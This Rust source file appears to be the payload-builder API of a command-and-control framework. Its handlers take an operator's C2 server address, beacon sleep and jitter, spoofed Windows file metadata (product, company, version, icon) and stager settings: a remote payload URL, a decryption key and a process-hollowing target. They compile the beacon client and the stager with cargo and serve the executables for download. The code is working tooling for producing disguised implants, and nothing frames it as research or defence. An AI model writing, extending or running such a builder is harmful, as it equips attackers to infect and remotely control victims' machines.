use axum::{
    extract::{Path, State},
    http::{header, StatusCode},
    response::Response,
    Json,
};
use shared::models::builder::BuildRecord;
use crate::{state::AppState, error::{ApiError, ApiResult}, auth::OperatorInfo, db::log_activity};
use tokio::process::Command;

#[derive(Debug, serde::Deserialize)]
pub struct CreateBuildRequest {
    target: String,
    mode: String,
    config_json: String,
    artifact_path: Option<String>,
    artifact_size: Option<i64>,
    status: String,
}

#[derive(Debug, serde::Deserialize)]
pub struct TriggerBuildRequest {
    server_ip: String,
    server_port: String,
    server_name: String,
    sleep_interval: String,
    jitter_pct: String,
    build_target: String,
    pe_desc: String,
    pe_product: String,
    pe_company: String,
    pe_version: String,
    pe_icon: String,

    build_stager_too: bool,
    stager_url: String,
    payload_key: String,
    pub stager_exec: String,
    pub hollow_target: String,
    pub stager_debug: bool,
}

pub async fn create_build(
    operator: OperatorInfo,
    State(state): State<AppState>,
    Json(req): Json<CreateBuildRequest>,
) -> ApiResult<Json<serde_json::Value>> {
    sqlx::query(
        "INSERT INTO builds (target, mode, config_json, artifact_path, artifact_size, status, build_log) VALUES (?, ?, ?, ?, ?, ?, '')"
    )
    .bind(&req.target)
    .bind(&req.mode)
    .bind(&req.config_json)
    .bind(&req.artifact_path)
    .bind(req.artifact_size)
    .bind(&req.status)
    .execute(&state.db)
    .await?;

    log_activity(
        &state.db,
        None,
        &format!(
            "build_created {} {} by {}",
            req.target, req.mode, operator.username
        ),
        None,
    );
    Ok(Json(serde_json::json!({ "status": "ok" })))
}

pub async fn list_builds(
    _operator: OperatorInfo,
    State(state): State<AppState>,
) -> ApiResult<Json<Vec<BuildRecord>>> {
    use sqlx::Row;
    let rows = sqlx::query(
        "SELECT id, target, mode, config_json, artifact_path, artifact_size, status, build_log, created_at FROM builds ORDER BY id DESC LIMIT 20"
    )
    .fetch_all(&state.db)
    .await?;

    let builds: Vec<BuildRecord> = rows
        .iter()
        .map(|row| BuildRecord {
            id: row.get("id"),
            target: row.get("target"),
            mode: row.get("mode"),
            config_json: row.get("config_json"),
            artifact_path: row.get("artifact_path"),
            artifact_size: row.get("artifact_size"),
            status: row.get("status"),
            build_log: row.get("build_log"),
            created_at: row.get("created_at"),
        })
        .collect();

    Ok(Json(builds))
}

pub async fn trigger_build(
    operator: OperatorInfo,
    State(state): State<AppState>,
    Json(req): Json<TriggerBuildRequest>,
) -> ApiResult<Json<serde_json::Value>> {
    let mode = "release".to_string();
    let config_json = serde_json::json!({
        "server_ip": req.server_ip,
        "server_port": req.server_port,
        "server_name": req.server_name,
        "sleep_interval": req.sleep_interval,
        "jitter_pct": req.jitter_pct,
    }).to_string();

    let res = sqlx::query(
        "INSERT INTO builds (target, mode, config_json, artifact_path, artifact_size, status, build_log) VALUES (?, ?, ?, NULL, NULL, 'building', '')"
    )
    .bind(&req.build_target)
    .bind(&mode)
    .bind(&config_json)
    .execute(&state.db)
    .await?;

    let build_id = res.last_insert_rowid();

    log_activity(
        &state.db,
        None,
        &format!(
            "build_triggered id: {} target: {} by {}",
            build_id, req.build_target, operator.username
        ),
        None,
    );

    // Spawn background compilation task
    let db = state.db.clone();
    tokio::spawn(async move {
        let _ = run_background_build(build_id, req, db).await;
    });

    Ok(Json(serde_json::json!({
        "status": "ok",
        "build_id": build_id
    })))
}

pub async fn get_build_status(
    _operator: OperatorInfo,
    State(state): State<AppState>,
    Path(id): Path<i64>,
) -> ApiResult<Json<serde_json::Value>> {
    use sqlx::Row;
    let row = sqlx::query("SELECT status, build_log, artifact_path, artifact_size FROM builds WHERE id = ?")
        .bind(id)
        .fetch_optional(&state.db)
        .await?;

    if let Some(r) = row {
        Ok(Json(serde_json::json!({
            "status": r.get::<String, _>("status"),
            "build_log": r.get::<String, _>("build_log"),
            "artifact_path": r.get::<Option<String>, _>("artifact_path"),
            "artifact_size": r.get::<Option<i64>, _>("artifact_size"),
        })))
    } else {
        Err(ApiError::NotFound("Build record not found".to_string()))
    }
}

pub async fn download_build(
    _operator: OperatorInfo,
    State(_state): State<AppState>,
    Path(filename): Path<String>,
) -> Response {
    // Sanitize filename to prevent directory traversal
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return Response::builder()
            .status(StatusCode::BAD_REQUEST)
            .body(axum::body::Body::from("Invalid filename"))
            .unwrap();
    }

    let manifest_dir = env!("CARGO_MANIFEST_DIR");
    let payload_dir = std::path::PathBuf::from(manifest_dir).join("payload");
    let filepath = payload_dir.join(&filename);

    if !filepath.exists() {
        return Response::builder()
            .status(StatusCode::NOT_FOUND)
            .body(axum::body::Body::from("File not found"))
            .unwrap();
    }

    match tokio::fs::read(&filepath).await {
        Ok(bytes) => Response::builder()
            .status(StatusCode::OK)
            .header(header::CONTENT_TYPE, "application/octet-stream")
            .header(
                header::CONTENT_DISPOSITION,
                format!("attachment; filename=\"{filename}\""),
            )
            .body(axum::body::Body::from(bytes))
            .unwrap(),
        Err(_) => Response::builder()
            .status(StatusCode::INTERNAL_SERVER_ERROR)
            .body(axum::body::Body::from("Failed to read build file"))
            .unwrap(),
    }
}

async fn run_background_build(build_id: i64, req: TriggerBuildRequest, db: sqlx::SqlitePool) -> Result<(), ApiError> {
    let mut log_accumulator = String::new();

    // Helper to periodically/at checkpoints write current log & status
    let update_progress = |status: &str, path: Option<&str>, size: Option<i64>, logs: &str| {
        let db_clone = db.clone();
        let status = status.to_string();
        let path = path.map(String::from);
        let logs = logs.to_string();
        async move {
            let _ = sqlx::query(
                "UPDATE builds SET status = ?, artifact_path = ?, artifact_size = ?, build_log = ? WHERE id = ?"
            )
            .bind(status)
            .bind(path)
            .bind(size)
            .bind(logs)
            .bind(build_id)
            .execute(&db_clone)
            .await;
        }
    };

    update_progress("building", None, None, &log_accumulator).await;

    // 1. Locate Workspace Root
    let mut workspace_root = std::env::current_exe().unwrap_or_else(|_| std::env::current_dir().unwrap());
    loop {
        if workspace_root.join("client").exists() && workspace_root.join("server").exists() {
            break;
        }
        if !workspace_root.pop() {
            workspace_root = std::env::current_dir().unwrap();
            break;
        }
    }

    // 2. Setup Client build configurations
    let server_addr = format!("{}:{}", req.server_ip, req.server_port);
    log_accumulator.push_str("> Environment variables (Client):\n");
    log_accumulator.push_str(&format!("  C2_SERVER_ADDR  = {server_addr}\n"));
    log_accumulator.push_str(&format!("  C2_SERVER_NAME  = {}\n", req.server_name));
    log_accumulator.push_str(&format!("  C2_SLEEP_INTERVAL = {}\n", req.sleep_interval));
    log_accumulator.push_str(&format!("  BEACON_JITTER_PCT   = {}\n", req.jitter_pct));
    log_accumulator.push_str(&format!("  PE_FILE_DESCRIPTION = {}\n", req.pe_desc));
    log_accumulator.push_str(&format!("  PE_PRODUCT_NAME = {}\n", req.pe_product));
    log_accumulator.push_str(&format!("  PE_COMPANY_NAME = {}\n", req.pe_company));
    log_accumulator.push_str(&format!("  PE_FILE_VERSION = {}\n", req.pe_version));
    if !req.pe_icon.is_empty() {
        log_accumulator.push_str(&format!("  PE_ICON_PATH = {}\n", req.pe_icon));
    }
    log_accumulator.push('\n');

    let mut args = vec!["build".to_string(), "-p".into(), "client".into(), "--release".into()];
    let rust_target = match req.build_target.as_str() {
        "windows-x86" => Some("i686-pc-windows-msvc"),
        "windows-x64" => None,
        "linux-x64" => Some("x86_64-unknown-linux-gnu"),
        _ => None,
    };
    if let Some(t) = rust_target {
        args.push("--target".into());
        args.push(t.into());
    }

    log_accumulator.push_str(&format!("> cargo {}\n\n", args.join(" ")));
    update_progress("building", None, None, &log_accumulator).await;

    let mut cmd = Command::new("cargo");
    cmd.args(&args)
        .current_dir(&workspace_root)
        .env("C2_SERVER_ADDR", &server_addr)
        .env("C2_SERVER_NAME", &req.server_name)
        .env("C2_SLEEP_INTERVAL", &req.sleep_interval)
        .env("BEACON_JITTER_PCT", &req.jitter_pct)
        .env("PE_FILE_DESCRIPTION", &req.pe_desc)
        .env("PE_PRODUCT_NAME", &req.pe_product)
        .env("PE_COMPANY_NAME", &req.pe_company)
        .env("PE_FILE_VERSION", &req.pe_version);

    if !req.pe_icon.is_empty() {
        cmd.env("PE_ICON_PATH", &req.pe_icon);
    }

    let output = match cmd.output().await {
        Ok(out) => out,
        Err(e) => {
            log_accumulator.push_str(&format!("✗ Failed to run cargo client build: {e}\n"));
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal(e.to_string()));
        }
    };

    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    if !stdout.is_empty() {
        log_accumulator.push_str(&stdout);
        log_accumulator.push('\n');
    }
    if !stderr.is_empty() {
        log_accumulator.push_str(&stderr);
        log_accumulator.push('\n');
    }

    if !output.status.success() {
        log_accumulator.push_str("✗ Client build failed\n");
        update_progress("failed", None, None, &log_accumulator).await;
        return Err(ApiError::Internal("Client compilation failed".to_string()));
    }

    let exe_name = if req.build_target.starts_with("windows") {
        "client.exe"
    } else {
        "client"
    };
    let out_dir = "release";
    let client_artifact = if let Some(t) = rust_target {
        workspace_root.join("target").join(t).join(out_dir).join(exe_name)
    } else {
        workspace_root.join("target").join(out_dir).join(exe_name)
    };

    if !client_artifact.exists() {
        log_accumulator.push_str("✗ Client artifact not found on disk after build success\n");
        update_progress("failed", None, None, &log_accumulator).await;
        return Err(ApiError::Internal("Artifact missing".to_string()));
    }

    let client_size = std::fs::metadata(&client_artifact).map_or(0, |m| m.len());
    log_accumulator.push_str(&format!("✓ Client Output: {} ({})\n\n", client_artifact.display(), client_size));
    update_progress("building", None, None, &log_accumulator).await;

    // Copy client artifact to serving directory
    let manifest_dir = env!("CARGO_MANIFEST_DIR");
    let payload_dir = std::path::PathBuf::from(manifest_dir).join("payload");
    let _ = std::fs::create_dir_all(&payload_dir);

    let client_download_name = format!("client_{build_id}.exe");
    let client_dest = payload_dir.join(&client_download_name);
    if let Err(e) = std::fs::copy(&client_artifact, &client_dest) {
        log_accumulator.push_str(&format!("✗ Failed to copy client to serving folder: {e}\n"));
        update_progress("failed", None, None, &log_accumulator).await;
        return Err(ApiError::Internal(e.to_string()));
    }

    let mut final_path = client_download_name.clone();
    let mut final_size = client_size as i64;

    if req.build_stager_too {
        // --- STAGER BUILD ---
        log_accumulator.push_str("======================================\n");
        log_accumulator.push_str("> Environment variables (Stager):\n");
        log_accumulator.push_str(&format!("  STAGER_URL         = {}\n", req.stager_url));
        log_accumulator.push_str(&format!("  STAGER_KEY         = {}\n", req.payload_key));
        log_accumulator.push_str(&format!("  STAGER_EXEC_METHOD = {}\n", req.stager_exec));
        if req.stager_exec == "hollowing" {
            log_accumulator.push_str(&format!("  STAGER_HOLLOW_TARGET = {}\n", req.hollow_target));
        }
        if !req.pe_icon.is_empty() {
            log_accumulator.push_str(&format!("  PE_ICON_PATH = {}\n", req.pe_icon));
        }
        if req.stager_debug {
            log_accumulator.push_str("  STAGER_DEBUG = 1\n");
        }
        log_accumulator.push('\n');

        let stager_args = vec!["build".to_string(), "-p".into(), "stager".into(), "--release".into()];
        log_accumulator.push_str(&format!("> cargo {}\n\n", stager_args.join(" ")));
        update_progress("building", None, None, &log_accumulator).await;

        let mut stager_cmd = Command::new("cargo");
        stager_cmd.args(&stager_args)
            .current_dir(&workspace_root)
            .env("STAGER_URL", &req.stager_url)
            .env("STAGER_KEY", &req.payload_key)
            .env("STAGER_EXEC_METHOD", &req.stager_exec)
            .env("PE_FILE_DESCRIPTION", &req.pe_desc)
            .env("PE_PRODUCT_NAME", &req.pe_product)
            .env("PE_COMPANY_NAME", &req.pe_company)
            .env("PE_FILE_VERSION", &req.pe_version);

        if req.stager_exec == "hollowing" {
            stager_cmd.env("STAGER_HOLLOW_TARGET", &req.hollow_target);
        }
        if req.stager_debug {
            stager_cmd.env("STAGER_DEBUG", "1");
        }
        if !req.pe_icon.is_empty() {
            stager_cmd.env("PE_ICON_PATH", &req.pe_icon);
        }

        let stager_output = match stager_cmd.output().await {
            Ok(out) => out,
            Err(e) => {
                log_accumulator.push_str(&format!("✗ Failed to run cargo stager build: {e}\n"));
                update_progress("failed", None, None, &log_accumulator).await;
                return Err(ApiError::Internal(e.to_string()));
            }
        };

        let stager_stdout = String::from_utf8_lossy(&stager_output.stdout);
        let stager_stderr = String::from_utf8_lossy(&stager_output.stderr);
        if !stager_stdout.is_empty() {
            log_accumulator.push_str(&stager_stdout);
            log_accumulator.push('\n');
        }
        if !stager_stderr.is_empty() {
            log_accumulator.push_str(&stager_stderr);
            log_accumulator.push('\n');
        }

        if !stager_output.status.success() {
            log_accumulator.push_str("✗ Stager build failed\n");
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Stager compilation failed".to_string()));
        }

        let stager_artifact = workspace_root.join("target").join("release").join("stager.exe");
        if !stager_artifact.exists() {
            log_accumulator.push_str("✗ Stager artifact not found on disk after build success\n");
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Stager artifact missing".to_string()));
        }

        let stager_size = std::fs::metadata(&stager_artifact).map_or(0, |m| m.len());
        log_accumulator.push_str(&format!("✓ Stager Output: {} ({})\n", stager_artifact.display(), stager_size));

        let stager_download_name = format!("stager_{build_id}.exe");
        let stager_dest = payload_dir.join(&stager_download_name);
        if let Err(e) = std::fs::copy(&stager_artifact, &stager_dest) {
            log_accumulator.push_str(&format!("✗ Failed to copy stager to serving folder: {e}\n"));
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal(e.to_string()));
        }

        final_path = stager_download_name;
        final_size = stager_size as i64;
    }

    log_accumulator.push_str("\n✓ Build process finished successfully!\n");
    update_progress("success", Some(&final_path), Some(final_size), &log_accumulator).await;

    Ok(())
}
